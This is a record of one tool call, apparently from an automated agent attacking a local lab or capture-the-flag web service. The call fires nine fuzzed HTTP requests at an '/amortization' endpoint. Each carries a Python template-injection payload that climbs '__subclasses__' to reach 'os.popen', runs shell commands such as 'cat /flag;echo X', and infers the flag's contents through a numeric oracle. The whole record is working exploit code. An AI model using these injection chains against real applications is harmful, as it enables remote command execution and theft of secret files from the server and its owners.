# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y"},"max-body-size":40,"max-requests":9,"packet":"GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n","timeout":10,"variables":{"expr":["().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag%3Becho%20X%27).read().count(%27X%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag%3Becho%20X%27).read().startswith(%27X%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27echo%20X%3Bcat%20/flag%27).read().count(%27X%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27echo%20X%3Bcat%20/flag%27).read().startswith(%27X%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27echo%20X%20%7C%20cat%20/flag%27).read().count(%27X%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag%20%7C%20grep%20X%27).read().count(%27X%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27sed%20X%27).read().count(%27X%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%20%3B%20echo%20X%27).read().count(%27X%27)*100","().__class__.__base__.__subclasses__()[326].__init__.__globals__[%27os%27].popen(%27cat%20/flag*%3Becho%20X%27).read().count(%27X%27)*100"]}},"identifier":"separator_syntax_probe"}
```

